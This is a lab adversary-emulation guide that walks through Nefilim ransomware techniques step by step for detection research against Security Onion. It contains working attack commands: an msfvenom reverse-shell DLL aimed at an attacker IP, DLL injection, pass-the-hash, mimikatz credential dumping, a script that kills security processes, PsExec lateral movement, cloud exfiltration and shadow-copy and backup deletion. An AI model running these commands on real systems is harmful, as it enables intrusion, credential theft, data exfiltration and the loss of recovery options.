This page contains the complete Adversary Emulation guide for the TTPs of Nefilim Ransomware. 

This guide is created by Buddy Tancio in reference to the GPEN GOLD research paper **"Adversary Emulation: Nefilim Ransomware vs. Security Onion"** 

## 4.1. Initial Access
**T1190: Exploit Public-Facing Application.** Nefilim operators exploit public-facing applications for initial access. In many cases, they use the CVE-2019-19781 Remote Code Execution vulnerability of Citrix Application Delivery Controllers (ADC) and gateway devices. The "cve-2019-19781_scanner.py" by [TrustedSec](https://github.com/trustedsec/cve-2019-19781) was used for the emulation. 

Type the following: <br>
`./cve-2019-19781_scanner.py 192.168.1.1/24 443`

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/CVE-2019-09781.png)

## 4.2 Persistence
**T1574.002: Hijack Execution Flow: DLL Side-Loading.** Nefilim operators have been seen to use DLL injection techniques. 

To emulate this, a malicious DLL “fsociety.dll” with “meterpreter/reverse_tcp” payload was first crafted using MSFvenom. 

`msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.30 LPORT=4949 -f dll > fsociety.dll`

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/msfvenom.png)

The listener "exploit/multi/handler" was then configured. This is where the compromised machine will connect to once the DLL Injection has been executed. 

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/multihandler.png)

Type run to start listening

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/multihandler2.png)

In the victim machine, download PowerSploit [Invoke-DllInjection.ps1](https://github.com/PowerShellMafia/PowerSploit/blob/master/CodeExecution/Invoke-DllInjection.ps1). Click "Raw" then download the file. 

In PowerShell, use Import-Module to load the Invoke-DllInjection.ps1 file. Type "R" if prompted by a Security Warning. 
![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/InvokeDLL.png)

Next, type Invoke-DllInjection to side load the malicious dll (fsociety.dll). For this example it was sideloaded to explorer.exe (PID 5800).

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/InvokeDLL4.png)

Once injected, it would connect to the attacker machine (192.168.1.30:1337) listening via “multi/handler” in Metasploit, which in turn would establish a “meterpreter reverse_tcp” shell. 

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/multihandler3.png)

## 4.3 Privilege Escalation
**T1068: Exploitation for privilege escalation.** This has been emulated using an executable CVE-2017-0213.exe developed by [Google Security Research](https://github.com/WindowsExploits/Exploits/tree/master/CVE-2017-0213) (Google Security Research, 2017). 

`.\CVE-2017-0213_x64.exe`

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/CVE-2017-0213.PNG)

## 4.4 Defense Evasion

**T1550: Use Alternate Authentication Material: Pass the Hash.** The “exploit/windows/smb/PsExec” module of Metasploit has been utilized to emulate the pass-the-hash technique. 

For this scenario, the Administrator NTLM password hashes acquired through hashdump were used to log in to win10-client1 (192.168.1.11) remotely. 
![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/hashdump.png)

In metasploit type the following:
`use exploit/windows/psexec`

Input the following parameters:
```
set rhosts 192.168.1.2
set SMBUser Administrator
set SMBPass
set payload windows/x64/meterpreter/reverse_tcp
set lport 1234
```
![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/psexec.png)

Type run, meterpreter shell will be established
![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/smbpsexec2.png)

**T1562.001: Impair Defenses: Disable or Modify Tools.** In this emulation, a free endpoint security [Immunet](https://www.immunet.com/index) was installed in win10-client1 (192.168.1.11). GMER and Revo Uninstaller were employed to terminate the “Immunet” process and then uninstall the program. 

In RevoUninstaller, locate Immunet then click Uninstall
![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/Immunet.PNG)

**T1070.004: Indicator Removal on Host: File Deletion.** Nefilim binary deletes itself after its infection routine. Since an actual Nefilim ransomware was not used for this exercise (a customized ransomware emulator has been employed), a manual delete on the file has been executed via the command line to generate a delete telemetry. 

`del "C:\Windows\Temp\nefilim_emulate.exe" /s /f /q`

## 4.5 Credential Access
**T1003: OS Credential Dumping.** Mimikatz was used to obtain username and password information which can be used to gain access to other systems in the network.

Dump password using mimikatz, type the following:

```
> mimikatz.exe
> log (logs to mimikatz.log)
> privilege::debug
> sekurlsa::logonpasswords
```
This dumps the user credentials:

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/mimikatz2.png)

**T1555: Credentials from Password Stores.** [Network Password Recovery](https://www.nirsoft.net/utils/network_password_recovery.html) by Nirsoft (NetPass) has been employed to extract passwords from browsers, emails, etc.

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/netpass.PNG)

## 4.6 Discovery
**T1082: System Information Discovery.** Nefilim queries the value of Cryptographic Machine GUID, which then used to produce a unique identifier for encryption/decryption processes. 

Commands to use:

`reg query HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Cryptography`

**T1046: Network Service Scanning.** [NetScan](https://www.softperfect.com/products/networkscanner/) (SoftPerfect, 2021) was used to discover machines on the network. 

Note: This is not included in any of the publicly available Threat Intelligence reports for Nefilim, but will use this in the emulation since there is no published info on how the attacker was able to obtain the list of machine IPs to encrypt. NetScan was executed in the machine win10-client1 (192.168.1.11) to scope active machines in the network.

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/NetScan.PNG)

**T1018: Remote system discovery.** Nefilim operators read the hosts file “C:\Windows\System32\drivers\etc\hosts” to get an inventory of other systems, and to discover the hostname to IP address mappings of remote systems. To accomplish this, the following commands were executed.

```
type C:\Windows\System32\drivers\etc\hosts
more C:\Windows\System32\drivers\etc\hosts
```

**T1482: Domain Trust Discovery.** AdFind and [BloodHound/SharpHound](https://github.com/BloodHoundAD/BloodHound) were utilized to extract Active Directory attributes, allowing adversaries to discover computers, users, and groups information. 

Run the following commands to extract the Active Directory information via AdFind.
```
adfind.exe -f “(objectcategory=person)” > ad_users.txt
adfind.exe -f “objectcategory=computer” > ad_computers.txt
adfind.exe -sc trustdmp > trustdmp.txt
adfind.exe -subnets -f (objectCategory=subnet) > subnets.txt
adfind.exe -gcb -sc trustdmp > trustdmp.txt
adfind.exe -sc domainlist > domainlist.txt
adfind.exe -sc dcmodes > dcmodes.txt
adfind.exe -sc dclist > dclist.txt
adfind.exe -sc computers_pwdnotreqd > computers_pwdnotreqd.txt
```
Run SharpHound.exe

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/sharphound2.png)

**T1083: File and Directory Discovery.**  Nefilim uses specific FileAPI functions such as FindFirstFileW, lstrcmpiW and FindNextFileW to discover files. Since a real sample of Nefilim Ransomware is not utilized for this exercise, as an alternative, the commands “tree” and “find” were employed to enumerate certain files in the machine. The following commands were executed.

```
tree
find /i "berenstain" C:\Users\user1.CORETECH\Documents\OperationBerenstain\*.txt
```

**T1049: System Network Connections Discovery.** To laterally transfer tools, commands to map admin shares were executed. 

```
net use \\ad-srv\c$
```

**T1016: System Network Configuration Discovery.** Adversaries collect information about the compromised machine and logged on user by executing commands for internal reconnaissance. Although these commands aren’t exactly found in any of the publicly available threat intelligence reports for Nefilim, these are common commands that can be seen in breach/intrusions. 

```
whoami
ipconfig
hostname
net localgroup administrators
```

## 4.7. Lateral Movement

**T1570: Lateral Tool Transfer.** Nefilim operators use batch files to transfer their tools and the Nefilim ransomware to their target machines. They utilize the “copy” command, WMI or PsExec to transfer the files to “C$\windows\temp”.  In this emulation, two batch files were created: copy_a.bat which contains a script that copies a.bat (a batch file that contains script to disable certain services), and copy_ran.bat which includes the script to copy nefilim_emulate.exe. The batch files were executed in the win10-client1 (192.168.1.11) machine transferring the files to ad-srv (192.168.1.2).   Listed below are the contents of each batch files.

Create the contents of a.bat using the following. This is a script that will disable specific services in the target machine. 

```
net stop W3Svc /y
taskkill /im fsgk32st.exe /f
taskkill /im snsrv.exe /f
taskkill /im qclean.exe /f
taskkill /im netsession_win.exe /f
taskkill /im smcgui.exe /f
taskkill /im dwhwizrd.exe /f
net stop / MMS /y
sc config McTaskManager start= disabled
taskkill /im wfxsnt40.exe /f
net stop MSSQL$PRACTTICEBGC /y
taskkill /im scanmailoutlook.exe /f
taskkill /im masvc.exe /f
sc config TSM start= disabled
taskkill /im drwebdc.exe /f
sc config NimbusWatcherService start= disabled
taskkill /im ngctw32.exe /f
taskkill /im thebat64.exe /f
taskkill /im smsectrl.exe /f
taskkill /im execstats.exe /f
taskkill /im networkagent.exe /f
```

Create the content of copy_a.bat using the following. This will copy a.bat to the target machine. 

```
start copy a.bat \\ad-srv\c$\windows\temp\
```

Create the content of copy_ran.bat using the following. This will copy nefilim_emulate.exe which is the ransomware emulator to the target machine.

```
start copy nefilim_emulate.exe \\ad-srv\c$\Users\studentadmin\Documents\OperationBerenstain\
```

All of the files should be in the same folder, and would look like this. 

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/batchfiles.PNG)

Run copy_a.bat and copy_ran.bat to copy the files over the target machine "ad-srv"

**T1021.002: Remote Services: SMB/Windows Admin Shares.** now that the files a.bat and nefilim_emulate.exe have been transferred over to "ad-srv" machine, PsExec is then utilized to execute the files remotely. Two batch files were created: PsExec_a.bat which will remotely execute a.bat, and PsExec_ran.bat which will remotely execute nefilim_emulate.exe. Listed below are the contents of each batch file. 

Create the contents of PsExec_a.bat using the following. This will execute a.bat to the target machine remotely. 

```
PsExec.exe \\ad-srv.demolab.tm -u demolab\studentadmin -p N0virus1 -s -d cmd.exe /c "c:\windows\temp\a.bat"
```

Create the contents of PsExec_ran.bat. This will execute nefilim_emulate.exe to the target machine remotely. 

```
PsExec.exe \\ad-srv.demolab.tm -u demolab\studentadmin -p N0virus1 -i "\\ad-srv.demolab.tm\C$\Users\studentadmin\Documents\OperationBerenstain\nefilim_emulate.exe"
```

All files should be in the same folder and will look like this.
![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/psexec2.png)

Run PsExec_a.bat and PsExec_ran.bat to run a.bat and nefilim_emulate.exe to the target machine remotely. 

## 4.8. Collection
**T1560.001: Archive Collected Data: Archive via Utility.** 7zip is utilized to archive the critical data prior to exfiltration. In this example all of the sensitive files are located in "Operation Berenstain" folder. 

This folder has been archived and transferred to MEGASync folder which is configured to sync to the cloud drive. 

The following commands was executed. 

```
7za.exe a -mx C:\Users\studentadmin\Documents\MEGASync\ad-srv.zip C:\Users\studentadmin\Documents\OperationBerenstain
```
## 4.9. Command and Control 

**T1071: Application Layer Protocol.** Nefilim operators download a Cobalt Strike beacon to establish a backdoor and remain persistent in the environment. Cobalt Strike is a legitimate Red Team tool; however, in the hands of the attacker, this can be abused maliciously. A Cobalt Strike beacon was emulated using [APTSimulator](https://github.com/NextronSystems/APTSimulator) (Nextron Systems, 2021). 

Run `APTsimulator.bat` via the command line

Press C to initiate the Cobalt Strike beacon

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/CobaltStrike.PNG)

## 4.10. Exfiltration
**T1567.002: Exfiltration Over Web Service: Exfiltration to Cloud Storage.** [MEGASync](https://mega.nz/sync) was used to exfiltrate data to cloud storage. After installing MEGASync to the machine, the folder “OperationBerenstain” has been archived and move the output zip file “ad-srv.zip” directly to the MEGASync folder. This folder is configured to sync to the cloud drive. Any files moved to this directly will automatically be exfiltrated. 

Install MEGASync to the machine. In this screenshot, any files moved to C:\Users\studentadmin\Documents\MEGASync folder will be synced to the cloud drive automatically

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/MEGASync.PNG)

## 4.11. Impact
**T1490: Inhibit System Recovery.** Nefilim executes several commands to delete volume shadow copies and backups. This is a common technique that ransomware employs to prevent recovery of encrypted files. 

wmic to delete all volume shadow copies on the system to prevent recovery. 
```
wmic shadowcopy delete
```
bcdedit.exe to disable automatic Windows recovery features by modifying boot configuration data.
```
bcdedit /set {default} recoveryenabled No
bcdedit /set {default} bootstatuspolicy ignoreallfailures
```

wbadmin to delete the backup catalog.
```
wbadmin delete catalog -quiet
```

**T1486: Data Encrypted for Impact.** Nefilim encrypts files on the target system using AES-128. An RSA-2048 embedded in the ransomware executable will then encrypt the AES encryption key, then drops a ransom note NEFILIM-DECRYPT.txt. In this emulation however, a ransomware emulator (nefilim_emulate.exe) was utilized, which is customized to only encrypt specific directories/files. 

The image below is the result of the encryption of nefilim_emulator.exe which was executed via PsExec as discussed in detail in the Lateral Movement Section.

![](https://github.com/btforensics/GPENBuddyT/blob/main/wiki_images/encrypted.PNG)